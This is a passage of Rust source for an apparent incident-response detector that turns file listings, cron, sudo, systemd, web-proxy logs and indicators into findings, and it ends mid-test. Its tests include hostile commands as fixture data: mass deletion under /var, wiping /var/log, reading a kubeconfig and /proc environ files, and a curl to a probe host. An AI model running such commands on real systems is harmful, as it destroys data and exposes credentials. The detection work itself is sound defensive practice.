        finding.confidence = if what.ends_with("by its name") { Confidence::Medium } else { Confidence::High };
        finding.category = "credential-access".into();
        finding.technique = "T1552.004".into();
        finding.tactic = "Credential Access".into();
        finding.title = "Secret file readable by every account".into();
        finding.reasoning = format!(
            "{path} is {what} with mode {:04o} (uid {}, gid {}, from the file listing): every account on the host can read it",
            mode & 0o7777,
            record["uid"],
            record["gid"]
        );
        finding.validation =
            "Confirm what the file holds; if it is a secret, treat it as exposed to every account that \
                              was used on the host, and look for reads of it in shell histories and audit records"
                .into();
        finding.time = record["changed"].as_str().map(str::to_string);
        finding.time_note = "the file's inode change time: when its mode or owner last changed".into();
        self.push(out, finding);
    }

    /// A file that makes something run or lets someone in, changed in the period under
    /// investigation or, without one, shortly before the collection was made.
    fn persistence_changed(&mut self, record: &Value, out: &mut Vec<Finding>) {
        let (path, host) = (text(record, "path"), text(record, "host"));
        let Some((what, technique, serious)) = persistence_path(path) else { return };
        if !text(record, "mode").starts_with('-') {
            return;
        }
        let changed = text(record, "changed");
        let Ok(at) = crate::timeline::parse_time(changed) else { return };
        let bounded = self.period.start.is_some() || self.period.end.is_some();
        let mut when = String::new();
        if bounded {
            if self.placed(changed) != Placed::Inside {
                return;
            }
            when.push_str("inside the period under investigation");
        } else {
            let Some(collected) = self.collected.get(host) else { return };
            let Ok(newest) = crate::timeline::parse_time(collected) else { return };
            let days = (newest - at) / 86_400_000_000_000;
            if at > newest || days > RECENT_DAYS {
                return;
            }
            when.push_str(&format!(
                "{days} days before the newest file of the collection ({collected}), which is about when it was made"
            ));
        }
        let mut finding = Finding::of_record(record, "execution-join");
        finding.id = "persistence-file-recently-changed".into();
        finding.severity = if serious { Level::High } else { Level::Medium };
        finding.confidence = Confidence::Low;
        finding.category = "persistence".into();
        finding.technique = technique.into();
        finding.tactic = "Persistence".into();
        finding.title = "File that grants access or runs at boot was changed recently".into();
        finding.reasoning = format!("{path} is {what}, and was last changed {changed}: {when}");
        // `touch` and `cp -p` set the modification time and cannot set the change time.
        let modified = text(record, "modified");
        if let Ok(written) = crate::timeline::parse_time(modified) {
            if at - written > 86_400_000_000_000 {
                finding.reasoning.push_str(&format!(
                    "; its modification time, {modified}, is more than a day earlier, as when a file is copied \
                     with its times or has them set by hand"
                ));
            }
        }
        finding.validation = "Read the file and tell what in it is new; ask the host's owner whether the change \
                              was theirs; look in the timeline for the logins and commands of that minute"
            .into();
        finding.time = Some(changed.to_string());
        finding.time_note = "the file's inode change time: when its content, mode or owner last changed".into();
        self.push(out, finding);
    }

    fn count_web(&mut self, record: &Value) {
        let artifact = text(record, "artifact");
        let Some(ip) = schema::field(record, "source.ip").and_then(|v| v.as_str().map(str::to_string)) else { return };
        let time = schema::field(record, "@timestamp").and_then(|v| v.as_str().map(str::to_string)).unwrap_or_default();
        let status = schema::field(record, "http.response.status_code").and_then(|v| v.as_u64());
        let placed = self.placed(&time);
        let log = self.web.entry((text(record, "host").to_string(), artifact.to_string())).or_default();
        let error = !text(record, "error").is_empty();
        let no_server = text(record, "server") == "<NOSRV>";
        log.total += 1;
        log.no_server += u64::from(no_server);
        log.connection_errors += u64::from(error);
        stamp(&mut log.first, &mut log.last, &time);
        if let Some(status) = status {
            *log.statuses.entry(status).or_default() += 1;
        }
        if placed == Placed::Inside {
            log.inside_total += 1;
            log.inside_no_server += u64::from(no_server);
            stamp(&mut log.inside_first, &mut log.inside_last, &time);
        }
        if !log.clients.contains_key(&ip) && log.clients.len() >= MAX_CLIENTS {
            log.clients_dropped = true;
            return;
        }
        let client = log.clients.entry(ip).or_default();
        // What a finding says of a client is what the client did in the period asked about.
        if placed == Placed::Outside {
            client.outside += 1;
            stamp(&mut client.outside_first, &mut client.outside_last, &time);
            return;
        }
        client.total += 1;
        client.no_server += u64::from(no_server);
        client.connection_errors += u64::from(error);
        stamp(&mut client.first, &mut client.last, &time);
        if let Some(status) = status {
            *client.statuses.entry(status).or_default() += 1;
            client.server_errors += u64::from((500..600).contains(&status));
        }
        let state = text(record, "termination_state");
        if !state.is_empty() && state != "----" && state != "--" {
            *client.states.entry(state.to_string()).or_default() += 1;
        }
        if let Some(path) = schema::field(record, "url.path").and_then(|v| v.as_str().map(str::to_string)) {
            if client.paths.len() < MAX_CLIENT_PATHS || client.paths.contains_key(&path) {
                *client.paths.entry(path).or_default() += 1;
            }
        }
    }

    /// One record that holds an indicator: counted for the finding the indicator gets on the
    /// host, and kept as an example while there is room.
    fn ioc_hit(&mut self, record: &Value, ioc: &crate::rules::Ioc) {
        *self.ioc_matches.entry(ioc.value.clone()).or_default() += 1;
        let time = schema::field(record, "@timestamp").and_then(|v| v.as_str().map(str::to_string)).unwrap_or_default();
        let inside = time.is_empty() || self.placed(&time) == Placed::Inside;
        let bounded = self.period.start.is_some() || self.period.end.is_some();
        let details = self.ioc_details.is_some();
        let hits = self.ioc_hits.entry((text(record, "host").to_string(), ioc.value.clone())).or_default();
        hits.note.clone_from(&ioc.note);
        hits.total += 1;
        *hits.artifacts.entry(text(record, "artifact").to_string()).or_default() += 1;
        if time.is_empty() {
            hits.untimed += 1;
        } else {
            stamp(&mut hits.first, &mut hits.last, &time);
            if inside {
                hits.inside += 1;
                stamp(&mut hits.first_inside, &mut hits.last_inside, &time);
            } else {
                hits.outside += 1;
            }
        }
        // An example inside the period is worth more than one outside it.
        let better = inside && !time.is_empty() && hits.examples.iter().any(|(is_inside, _)| !is_inside);
        let room = hits.examples.len() < IOC_EXAMPLES;
        if !(room || better || details) {
            return;
        }
        let mut finding = Finding::of_record(record, "ioc");
        finding.id = format!("ioc-{}", ioc.value);
        finding.severity = Level::High;
        finding.confidence = Confidence::High;
        finding.category = "indicator".into();
        finding.title = "Record matches an indicator".into();
        let note = if ioc.note.is_empty() { String::new() } else { format!(" ({})", ioc.note) };
        finding.reasoning = format!("the record holds the indicator `{}`{note}", ioc.value);
        finding.validation = "Read the records around this one in the timeline".into();
        self.bound_time(&mut finding);
        if bounded && !time.is_empty() {
            finding.in_period = Some(inside);
        }
        if let Some(out) = self.ioc_details.as_mut() {
            if let Ok(line) = crate::findings::to_jsonl(std::slice::from_ref(&finding)) {
                let _ = out.write_all(&line);
            }
        }
        let hits = self.ioc_hits.get_mut(&(finding.host.clone(), ioc.value.clone())).expect("counted above");
        if room {
            hits.examples.push((inside && !time.is_empty(), finding));
        } else if better {
            if let Some(slot) = hits.examples.iter_mut().rev().find(|(is_inside, _)| !is_inside) {
                *slot = (true, finding);
            }
        }
    }

    /// One finding per indicator and host, however many records hold it.
    fn ioc_findings(&mut self, out: &mut Vec<Finding>) {
        let bounded = self.period.start.is_some() || self.period.end.is_some();
        for ((host, value), hits) in std::mem::take(&mut self.ioc_hits) {
            let mut examples: Vec<&Finding> = hits.examples.iter().map(|(_, finding)| finding).collect();
            examples.sort_by(|a, b| (a.time.is_none(), &a.time).cmp(&(b.time.is_none(), &b.time)));
            let Some(first) = examples.first() else { continue };
            let mut finding = (*first).clone();
            let by_artifact =
                hits.artifacts.iter().map(|(artifact, n)| format!("{artifact}: {n}")).collect::<Vec<_>>().join(", ");
            let note = if hits.note.is_empty() { String::new() } else { format!(" ({})", hits.note) };
            let mut reasoning = format!("the indicator `{value}`{note} is in {} records ({by_artifact})", hits.total);
            if !hits.first.is_empty() {
                reasoning.push_str(&format!(", from {} to {}", hits.first, hits.last));
            }
            if bounded {
                reasoning.push_str(&format!("; {} inside the period", hits.inside));
                if hits.inside > 0 {
                    reasoning.push_str(&format!(" ({} to {})", hits.first_inside, hits.last_inside));
                }
                reasoning.push_str(&format!(", {} outside it", hits.outside));
            }
            if hits.untimed > 0 {
                reasoning.push_str(&format!("; {} have no time of their own", hits.untimed));
            }
            finding.host = host;
            finding.title = "Records match an indicator".into();
            finding.reasoning = reasoning;
            finding.validation =
                "Read the records around each match in the timeline; `--ioc-details` writes every match".into();
            let time = if hits.inside > 0 { &hits.first_inside } else { &hits.first };
            finding.time = (!time.is_empty()).then(|| time.clone());
            finding.time_note = if finding.time.is_none() {
                "none of the matching records has a time of its own".into()
            } else if bounded && hits.inside > 0 {
                "the first matching record inside the period".into()
            } else {
                "the first matching record".into()
            };
            finding.in_period = (bounded && finding.time.is_some()).then_some(hits.inside > 0);
            finding.source_line = None;
            finding.source_offset = None;
            finding.source_path =
                if hits.artifacts.len() == 1 && examples.iter().all(|e| e.source_path == first.source_path) {
                    first.source_path.clone()
                } else {
                    String::new()
                };
            if hits.artifacts.len() > 1 {
                finding.artifact = String::new();
            }
            finding.evidence = json!({
                "indicator": value,
                "records": hits.total,
                "inside_period": bounded.then_some(hits.inside),
                "outside_period": bounded.then_some(hits.outside),
                "without_time": hits.untimed,
                "by_artifact": hits.artifacts,
                "examples": examples.iter().map(|e| json!({
                    "artifact": e.artifact, "source_path": e.source_path, "source_line": e.source_line,
                    "time": e.time, "in_period": e.in_period,
                    "record": serde_json::from_str::<Value>(&e.evidence).unwrap_or(Value::Null),
                })).collect::<Vec<_>>(),
            })
            .to_string();
            out.push(finding);
        }
        if let Some(mut details) = self.ioc_details.take() {
            let _ = details.flush();
        }
    }

    /// Every detector on one record. `raw` is the record's JSON line, searched for indicators.
    pub fn evaluate(&mut self, record: &Value, raw: &[u8]) -> Vec<Finding> {
        let mut out = Vec::new();
        let artifact = text(record, "artifact");
        if artifact == "bodyfile" {
            self.setuid(record, &mut out);
            self.exposed_secret(record, &mut out);
            self.persistence_changed(record, &mut out);
        } else {
            let persistence = self.persistence(record, &mut out);
            self.commands(record, persistence);
            // A writable script in a cron or init directory is a persistence check of its own.
            if !(persistence && matches!(artifact, "init-d" | "cron-scripts")) {
                self.execution_joins(record, &mut out);
            }
            if matches!(artifact, "haproxy-log" | "web-access-log") {
                self.count_web(record);
            }
        }
        let rules = self.rules;
        for rule in rules.rules.iter().filter(|rule| rule.applies_to(artifact) && rule.matches(record)) {
            *self.rule_matches.entry(rule.id.clone()).or_default() += 1;
            let mut finding = rule.finding(record);
            self.bound_time(&mut finding);
            // A collection lists the running processes several times over (`ps -ef`, `ps aux`,
            // ...): a rule that matches a process matches each of its listings.
            match schema::command_line(record).filter(|_| artifact == "live-processes") {
                Some(command) => self.repeat(command_key(command), false, finding),
                None => self.push(&mut out, finding),
            }
        }
        let iocs = self.iocs;
        for ioc in iocs.find(raw) {
            self.ioc_hit(record, ioc);
        }
        out
    }

    /// The counts kept for web and proxy logs, as findings and as a summary for the report.
    pub fn finish(&mut self) -> (Vec<Finding>, Value) {
        let mut out = Vec::new();
        self.ioc_findings(&mut out);
        self.repeated_findings(&mut out);
        let bounded = self.period.start.is_some() || self.period.end.is_some();
        let mut summary = Vec::new();
        let web = std::mem::take(&mut self.web);
        for ((host, artifact), log) in &web {
            let mut clients: Vec<(&String, &Client)> = log.clients.iter().collect();
            clients.sort_by(|a, b| b.1.total.cmp(&a.1.total).then(a.0.cmp(b.0)));
            let top = |client: &Client| {
                let mut paths: Vec<(&String, &u64)> = client.paths.iter().collect();
                paths.sort_by(|a, b| b.1.cmp(a.1).then(a.0.cmp(b.0)));
                paths.into_iter().take(5).map(|(path, n)| format!("{path} ({n})")).collect::<Vec<_>>().join(", ")
            };
            let counts =
                |map: &BTreeMap<u64, u64>| map.iter().map(|(k, v)| format!("{k}: {v}")).collect::<Vec<_>>().join(", ");
            summary.push(json!({
                "host": host, "artifact": artifact, "requests": log.total, "first": log.first, "last": log.last,
                "statuses": log.statuses.iter().map(|(k, v)| (k.to_string(), json!(v))).collect::<serde_json::Map<_, _>>(),
                "no_server": log.no_server, "connection_errors": log.connection_errors, "clients": log.clients.len(),
                "requests_inside_period": bounded.then_some(log.inside_total),
                "clients_not_all_counted": log.clients_dropped,
                "top_clients": clients.iter().take(10).map(|(ip, c)| json!({
                    "client": ip, "requests": c.total, "server_errors": c.server_errors, "no_server": c.no_server,
                    "connection_errors": c.connection_errors, "first": c.first, "last": c.last,
                    "requests_outside_period": bounded.then_some(c.outside),
                    "statuses": c.statuses.iter().map(|(k, v)| (k.to_string(), json!(v))).collect::<serde_json::Map<_, _>>(),
                })).collect::<Vec<_>>(),
            }));
            let base = |id: &str, level: Level, title: &str, time: &str, reasoning: String, validation: &str| {
                let mut finding = Finding::of_record(&json!({"host": host, "artifact": artifact}), "aggregate");
                finding.id = id.to_string();
                finding.severity = level;
                finding.confidence = Confidence::Medium;
                finding.category = "web".into();
                finding.title = title.to_string();
                finding.time = (!time.is_empty()).then(|| time.to_string());
                finding.time_note = if bounded {
                    "the first of the counted requests; only requests inside the period are counted".into()
                } else {
                    "the first of the counted requests".into()
                };
                finding.reasoning = reasoning;
                finding.validation = validation.to_string();
                finding.evidence = String::new();
                finding
            };
            for (ip, client) in &clients {
                let beyond = if client.outside > 0 {
                    format!(
                        "; {} more requests from this client lie outside the period ({} to {}) and are not counted here",
                        client.outside, client.outside_first, client.outside_last
                    )
                } else {
                    String::new()
                };
                let answered: u64 = client.statuses.values().sum();
                if client.total >= 20 && answered > 0 && client.server_errors * 10 >= answered * 9 {
                    let seconds = span(&client.first, &client.last).unwrap_or(0.0);
                    let rate = if seconds > 0.0 {
                        format!(", {:.1} per minute", client.total as f64 * 60.0 / seconds)
                    } else {
                        String::new()
                    };
                    let states = client.states.iter().map(|(k, v)| format!("{k}: {v}")).collect::<Vec<_>>().join(", ");
                    let mut finding = base(
                        "web-client-requests-all-failed",
                        if client.total >= 500 { Level::High } else { Level::Medium },
                        "One client's requests were almost all answered with a server error",
                        &client.first,
                        format!(
                            "{ip} sent {} requests from {} to {}{rate}; statuses {}; {} had no server (<NOSRV>); termination states {}; most requested: {}{beyond}",
                            client.total, client.first, client.last, counts(&client.statuses), client.no_server, if states.is_empty() { "none".into() } else { states }, top(client)
                        ),
                        "A request answered 5xx by the proxy with no server never reached the application: establish whether the backend was down for everyone at that time, and whether this client had answered requests before or after",
                    );
                    finding.technique = "T1595.002".into();
                    finding.tactic = "Reconnaissance".into();
                    finding.evidence = json!({"client": ip, "requests": client.total, "statuses": counts(&client.statuses), "no_server": client.no_server, "first": client.first, "last": client.last, "requests_outside_period": bounded.then_some(client.outside)}).to_string();
                    self.push(&mut out, finding);
                }
                if client.connection_errors >= 20 {
                    let mut finding = base(
                        "web-client-connection-errors", Level::Low, "One client's connections repeatedly failed before any request", &client.first,
                        format!("{ip} had {} connections end before a request (TLS handshake failures and the like) from {} to {}{beyond}", client.connection_errors, client.first, client.last),
                        "Scanners and clients with an unsupported TLS version both cause this: compare with the client's other requests",
                    );
                    finding.technique = "T1595".into();
                    finding.tactic = "Reconnaissance".into();
                    finding.evidence = json!({"client": ip, "connection_errors": client.connection_errors}).to_string();
                    self.push(&mut out, finding);
                }
            }
            if log.inside_no_server >= 20 {
                let finding = base(
                    "web-backend-unavailable", Level::Info, "Requests had no server to go to", &log.inside_first,
                    format!("{} of {} requests in {artifact}{} had no server (<NOSRV>): the backend was down or refusing for part of {} to {}", log.inside_no_server, log.inside_total, if bounded { " inside the period" } else { "" }, log.inside_first, log.inside_last),
                    "Find when the backend stopped and started in the service and system logs: requests in that time were answered by the proxy alone",
                );
                self.push(&mut out, finding);
            }
        }
        (out, Value::Array(summary))
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::rules::Origin;

    fn no_lookup(_: &str, _: &str) -> Option<Meta> {
        None
    }

    fn run(records: &[Value], iocs: &Iocs, lookup: &dyn Fn(&str, &str) -> Option<Meta>) -> Vec<Finding> {
        let period = Period {
            start: crate::timeline::parse_time("2026-12-04").ok(),
            end: crate::timeline::parse_time("2026-12-06").ok(),
        };
        run_in(period, records, iocs, lookup)
    }

    fn run_in(
        period: Period,
        records: &[Value],
        iocs: &Iocs,
        lookup: &dyn Fn(&str, &str) -> Option<Meta>,
    ) -> Vec<Finding> {
        let mut rules = RuleSet::default();
        rules.add_text(crate::rules::BUILTIN_RULES, "builtin", Origin::Builtin);
        let modified = HashMap::from([(
            ("web01".to_string(), "bash-history".to_string(), "root/.bash_history".to_string()),
            "2026-12-05T02:00:00Z".to_string(),
        )]);
        let mut detector = Detector::new(&rules, iocs, period, lookup, modified);
        for record in records.iter().filter(|r| Detector::FIRST_PASS.contains(&text(r, "artifact"))) {
            detector.collect(record);
        }
        for record in records.iter().filter(|r| text(r, "artifact") == "bodyfile") {
            detector.has_listing(text(record, "host"));
            if detector.wants_listing_line(record.to_string().as_bytes()) {
                detector.listing(record);
            }
        }
        let mut out = Vec::new();
        for record in records {
            out.extend(detector.evaluate(record, record.to_string().as_bytes()));
        }
        out.extend(detector.finish().0);
        out
    }

    fn ids(findings: &[Finding]) -> Vec<(&str, Level)> {
        findings.iter().map(|f| (f.id.as_str(), f.severity)).collect()
    }

    fn listed(path: &str, mode: &str, uid: u32, gid: u32) -> Value {
        json!({"host":"web01","artifact":"bodyfile","source_path":"../bodyfile/bodyfile.txt","source_offset":1,"path":path,"mode":mode,"uid":uid,"gid":gid,
               "changed":"2026-12-04T21:00:00Z","suid":mode.contains('s'),"sgid":false,"world_writable":mode.as_bytes()[8] == b'w'})
    }

    #[test]
    fn listing_modes_are_read() {
        assert_eq!(mode_of_listing("-rwxrwxrwx"), Some(0o777));
        assert_eq!(mode_of_listing("-rwsr-xr-x"), Some(0o4755));
        assert_eq!(mode_of_listing("drwxrwxrwt"), Some(0o1777));
        assert_eq!(mode_of_listing("-rw-r-Sr--"), Some(0o2644));
        assert_eq!(mode_of_listing("lrwxrwxrwx"), None, "a link's own mode says nothing");
        assert_eq!(mode_of_listing("garbage"), None);
    }

    #[test]
    fn a_history_command_becomes_a_finding_bounded_by_the_file_time() {
        let history = json!({"host":"web01","artifact":"bash-history","source_path":"root/.bash_history","source_line":7,"user":"root","time":null,"command":"sudo find /var -type f -delete"});
        let timed = json!({"host":"web01","artifact":"sudo-log","source_path":"var/log/sudo.log","source_line":2,"user":"alice","run_user":"root","time":"2026-12-04T20:15:00Z","command":"/usr/bin/find /var -type f -delete"});
        let old = json!({"host":"web01","artifact":"audit-log","source_path":"var/log/audit/audit.log","source_offset":9,"record_type":"EXECVE","time":"2026-11-01T00:00:00Z","command":"rm -rf /var/log"});
        let mut out = run(&[history, timed, old], &Iocs::empty(), &no_lookup);
        // The order the records were given in: history, sudo, audit.
        out.sort_by_key(|f| ["bash-history", "sudo-log", "audit-log"].iter().position(|a| *a == f.artifact));
        assert_eq!(
            ids(&out),
            [
                ("command-system-destruction", Level::Critical),
                ("command-system-destruction", Level::Critical),
                ("command-log-destruction", Level::Critical)
            ]
        );
        assert_eq!(out[0].time, None);
        assert!(out[0].time_note.contains("last written 2026-12-05T02:00:00Z"), "{}", out[0].time_note);
        assert_eq!((out[0].in_period, out[1].in_period, out[2].in_period), (None, Some(true), Some(false)));
        assert_eq!((out[1].detector, out[1].source_line), ("command", Some(2)));
    }

    #[test]
    fn root_cron_running_a_world_writable_script() {
        let cron = json!({"host":"web01","artifact":"cron","source_path":"etc/cron.d/space","source_line":1,"kind":"job","schedule":"*/5 * * * *","user":"root","command":"/usr/local/scripts/trim-cache >/dev/null 2>&1"});
        let user_cron = json!({"host":"web01","artifact":"cron","source_path":"var/spool/cron/crontabs/alice","source_line":1,"kind":"job","schedule":"@daily","user":"","command":"/usr/local/scripts/trim-cache"});
        let fine = json!({"host":"web01","artifact":"cron","source_path":"etc/crontab","source_line":3,"kind":"job","schedule":"@daily","user":"root","command":"/usr/sbin/logrotate /etc/logrotate.conf"});
        let gone = json!({"host":"web01","artifact":"cron","source_path":"etc/crontab","source_line":4,"kind":"job","schedule":"@daily","user":"root","command":"bash /opt/gone.sh"});
        let records = [
            cron,
            user_cron,
            fine,
            gone,
            listed("/usr/local/scripts/trim-cache", "-rwxrwxrwx", 0, 0),
            listed("/usr/local/scripts", "drwxr-xr-x", 0, 0),
            listed("/usr/sbin/logrotate", "-rwxr-xr-x", 0, 0),
            listed("/usr/sbin", "drwxr-xr-x", 0, 0),
            listed("/opt", "drwxr-xr-x", 0, 0),
        ];
        let out = run(&records, &Iocs::empty(), &no_lookup);
        assert_eq!(
            ids(&out),
            [("exec-root-runs-world-writable-file", Level::Critical), ("exec-target-missing", Level::Low)]
        );
        assert!(
            out[0].reasoning.contains("/usr/local/scripts/trim-cache (mode 0777, uid 0, gid 0, from the file listing)"),
            "{}",
            out[0].reasoning
        );
        assert_eq!(
            (out[0].technique.as_str(), out[0].source_path.as_str(), out[0].source_line),
            ("T1053.003", "etc/cron.d/space", Some(1))
        );

        // On a merged-/usr system `/bin` is a link: what a job runs below it is not called missing.
        let merged = [
            json!({"host":"web01","artifact":"cron","source_path":"etc/crontab","source_line":9,"kind":"job","schedule":"@daily","user":"root","command":"/bin/run-parts /etc/cron.daily"}),
            listed("/bin", "lrwxrwxrwx", 0, 0),
        ];
        assert_eq!(ids(&run(&merged, &Iocs::empty(), &no_lookup)), []);

        // Without a listing, the collection's own copy of the file answers; and nothing is called missing.
        let lookup = |_: &str, path: &str| {
            (path == "/usr/local/scripts/trim-cache").then_some(Meta {
                mode: 0o775,
                uid: 0,
                gid: 1001,
                origin: "the collected file",
            })
        };
        let out = run(&records[..4], &Iocs::empty(), &lookup);
        assert_eq!(ids(&out), [("exec-root-runs-group-writable-file", Level::High)]);
    }

    #[test]
    fn units_scripts_sudo_rules_and_setuid_files() {
        let unit = json!({"host":"web01","artifact":"systemd-units","source_path":"etc/systemd/system/app.service","unit":"app.service","unit_type":"service","exec_start":"/srv/app/run.sh --serve","run_user":null});
        let own_user = json!({"host":"web01","artifact":"systemd-units","source_path":"etc/systemd/system/web.service","unit":"web.service","unit_type":"service","exec_start":"/srv/app/run.sh","run_user":"www-data"});
        let sudo = json!({"host":"web01","artifact":"sudoers","source_path":"etc/sudoers.d/ops","source_line":1,"kind":"rule","who":"ops","hosts":"ALL","run_as":"root","nopasswd":true,"commands":"/opt/tools/backup.sh, /usr/bin/systemctl restart app"});
        let init = json!({"host":"web01","artifact":"init-d","source_path":"etc/init.d/custom","size":10,"mode":"100777","uid":0,"gid":0});
        let records = [
            unit,
            own_user,
            sudo,
            init,
            listed("/srv/app/run.sh", "-rwxr-xr-x", 1001, 1001),
            listed("/srv/app", "drwxrwxrwx", 0, 0),
            listed("/opt/tools/backup.sh", "-rwxrwxr-x", 0, 1002),
            listed("/home/alice/rootsh", "-rwsr-xr-x", 0, 0),
            listed("/usr/bin/passwd", "-rwsr-xr-x", 0, 0),
        ];
        let out = run(&records, &Iocs::empty(), &no_lookup);
        let found: Vec<(&str, &str)> = out.iter().map(|f| (f.id.as_str(), f.artifact.as_str())).collect();
        assert_eq!(
            found,
            [
                ("exec-root-runs-file-owned-by-other-user", "systemd-units"),
                ("exec-root-runs-file-in-writable-directory", "systemd-units"),
                ("exec-root-runs-group-writable-file", "sudoers"),
                ("cron-script-writable", "init-d"),
                ("setuid-file-in-unusual-location", "bodyfile"),
            ]
        );
        assert!(out[2].reasoning.starts_with("a sudo rule lets ops run /opt/tools/backup.sh"), "{}", out[2].reasoning);
        assert_eq!(out[4].time.as_deref(), Some("2026-12-04T21:00:00Z"));
    }

    #[test]
    fn one_client_all_503_is_one_finding() {
        let mut records = Vec::new();
        for n in 0..640 {
            records.push(json!({"host":"web01","artifact":"haproxy-log","source_path":"var/log/haproxy.log","source_offset":n,"time":format!("2026-12-04T20:{:02}:{:02}Z", n / 60, n % 60),
                "client_ip":"203.0.113.9","backend":"app","server":"<NOSRV>","status":503,"termination_state":"SC--","method":"GET","request":"GET /zq7probe/x HTTP/1.1","error":""}));
        }
        for n in 0..30 {
            records.push(json!({"host":"web01","artifact":"haproxy-log","source_path":"var/log/haproxy.log","source_offset":9000 + n,"time":"2026-12-04T19:00:00Z",
                "client_ip":"198.51.100.20","backend":"app","server":"s1","status":200,"termination_state":"----","method":"GET","request":"GET / HTTP/1.1","error":""}));
        }
        // The same client goes on after the period: those requests are counted apart.
        for n in 0..100 {
            records.push(json!({"host":"web01","artifact":"haproxy-log","source_path":"var/log/haproxy.log","source_offset":20000 + n,"time":format!("2026-12-06T08:00:{:02}Z", n % 60),
                "client_ip":"203.0.113.9","backend":"app","server":"<NOSRV>","status":503,"termination_state":"SC--","method":"GET","request":"GET /zq7probe/x HTTP/1.1","error":""}));
        }
        let iocs = Iocs::from_text("zq7probe\n").unwrap();
        let out = run(&records, &iocs, &no_lookup);
        let aggregate: Vec<&Finding> = out.iter().filter(|f| f.detector == "aggregate").collect();
        assert_eq!(
            ids(&out[out.len() - 2..]),
            [("web-client-requests-all-failed", Level::High), ("web-backend-unavailable", Level::Info)]
        );
        assert_eq!(aggregate.len(), 2);
        let reasoning = &aggregate[0].reasoning;
        assert!(reasoning.starts_with("203.0.113.9 sent 640 requests from 2026-12-04T20:00:00Z to 2026-12-04T20:10:39Z, 60.1 per minute; statuses 503: 640; 640 had no server"), "{reasoning}");
        assert!(reasoning.contains("SC--: 640") && reasoning.contains("/zq7probe/x (640)"), "{reasoning}");
        assert!(
            reasoning.ends_with("; 100 more requests from this client lie outside the period (2026-12-06T08:00:00Z to 2026-12-06T08:00:59Z) and are not counted here"),
            "{reasoning}"
        );
        assert_eq!(aggregate[0].in_period, Some(true));
        assert!(
            aggregate[1].reasoning.starts_with("640 of 670 requests in haproxy-log inside the period"),
            "{}",
            aggregate[1].reasoning
        );
        // The indicator is in 740 records: one finding says so, with a few of them as examples.
        let indicator: Vec<&Finding> = out.iter().filter(|f| f.detector == "ioc").collect();
        assert_eq!(indicator.len(), 1);
        let finding = indicator[0];
        assert_eq!((finding.id.as_str(), finding.in_period), ("ioc-zq7probe", Some(true)));
        assert_eq!(finding.time.as_deref(), Some("2026-12-04T20:00:00Z"));
        assert_eq!(
            finding.reasoning,
            "the indicator `zq7probe` is in 740 records (haproxy-log: 740), from 2026-12-04T20:00:00Z to 2026-12-06T08:00:59Z; \
             640 inside the period (2026-12-04T20:00:00Z to 2026-12-04T20:10:39Z), 100 outside it"
        );
        let evidence: Value = serde_json::from_str(&finding.evidence).unwrap();
        assert_eq!((evidence["records"].as_u64(), evidence["inside_period"].as_u64()), (Some(740), Some(640)));
        let examples = evidence["examples"].as_array().unwrap();
        assert_eq!(examples.len(), 5);
        assert!(examples.iter().all(|e| e["in_period"] == true && e["record"]["client_ip"] == "203.0.113.9"));
    }

    #[test]
    fn every_indicator_match_can_be_written_as_well() {
        use std::sync::{Arc, Mutex};
        struct Shared(Arc<Mutex<Vec<u8>>>);
        impl std::io::Write for Shared {
            fn write(&mut self, bytes: &[u8]) -> std::io::Result<usize> {
                self.0.lock().unwrap().extend_from_slice(bytes);
                Ok(bytes.len())
            }
            fn flush(&mut self) -> std::io::Result<()> {
                Ok(())
            }
        }
        let rules = RuleSet::default();
        let iocs = Iocs::from_text("zq7probe\n").unwrap();
        let written = Arc::new(Mutex::new(Vec::new()));
        let mut detector = Detector::new(&rules, &iocs, Period { start: None, end: None }, &no_lookup, HashMap::new());
        detector.write_ioc_details(Box::new(Shared(written.clone())));
        for n in 0..40 {
            let record = json!({"host":"web01","artifact":"bash-history","source_path":"root/.bash_history","source_line":n,"command":"curl http://zq7probe.example/x"});
            assert!(detector.evaluate(&record, record.to_string().as_bytes()).is_empty());
        }
        let out = detector.finish().0;
        assert_eq!(out.len(), 1);
        assert_eq!((out[0].time.as_deref(), out[0].in_period), (None, None));
        assert!(
            out[0].reasoning.ends_with("is in 40 records (bash-history: 40); 40 have no time of their own"),
            "{}",
            out[0].reasoning
        );
        assert_eq!(written.lock().unwrap().iter().filter(|b| **b == b'\n').count(), 40);
    }

    #[test]
    fn a_program_run_again_and_again_is_one_finding() {
        let run_of = |n: u32, command: &str| {
            json!({"host":"web01","artifact":"audit-log","source_path":"var/log/audit/audit.log","source_line":n,
                   "time":format!("2026-12-04T20:00:{n:02}Z"),"type":"EXECVE","command":command})
        };
        let mut records: Vec<Value> = (0..40)
            .map(|n| run_of(n, "/home/alice/.vscode-server/cli/servers/Stable-0a1b/server/node /srv/app.js --port 9"))
            .collect();
        records.extend((0..3).map(|n| run_of(50 + n, "/home/alice/.cache/.x/agent --quiet")));
        let out = run(&records, &Iocs::empty(), &no_lookup);
        let hidden: Vec<&Finding> = out.iter().filter(|f| f.id == "command-runs-hidden-path").collect();
        assert_eq!(hidden.len(), 2, "{:?}", hidden.iter().map(|f| &f.reasoning).collect::<Vec<_>>());
        let (agent, editor) = (hidden[0], hidden[1]);
        // The editor's server: low, once, with the count. The other program stays a lead.
        assert_eq!((editor.severity, editor.time.as_deref()), (Level::Low, Some("2026-12-04T20:00:00Z")));
        assert!(
            editor.reasoning.ends_with("/server/node was run 40 times in the records searched, from 2026-12-04T20:00:00Z to 2026-12-04T20:00:39Z"),
            "{}",
            editor.reasoning
        );
        assert_eq!(agent.severity, Level::Medium);
        assert!(agent.reasoning.contains("/home/alice/.cache/.x/agent was run 3 times"), "{}", agent.reasoning);
    }

    #[test]
    fn a_command_in_several_logs_is_one_finding() {
        let logged = |artifact: &str, path: &str, second: u32, command: &str| {
            json!({"host":"web01","artifact":artifact,"source_path":path,"source_line":second,"user":"alice",
                   "time":format!("2026-12-04T20:00:{second:02}Z"),"command":command})
        };
        let key = "/usr/bin/cat /home/bob/.kube/config";
        let mut records = vec![
            logged("sudo-log", "var/log/sudo.log", 5, key),
            logged("auth-log", "var/log/secure", 5, key),
            logged("journald", "var/log/journal/system.journal", 5, key),
            logged("sudo-log", "var/log/sudo.log", 9, key),
        ];
        // Process ids differ from one run to the next.
        records.extend((0..6).map(|n| {
            logged("sudo-log", "var/log/sudo.log", 20 + n, &format!("/usr/bin/cat /proc/{}/environ", 4000 + n))
        }));
        let out = run(&records, &Iocs::empty(), &no_lookup);
        assert_eq!(
            ids(&out),
            [("command-credential-store-access", Level::High), ("command-process-memory-read", Level::Medium)]
        );
        assert!(
            out[0].reasoning.ends_with(
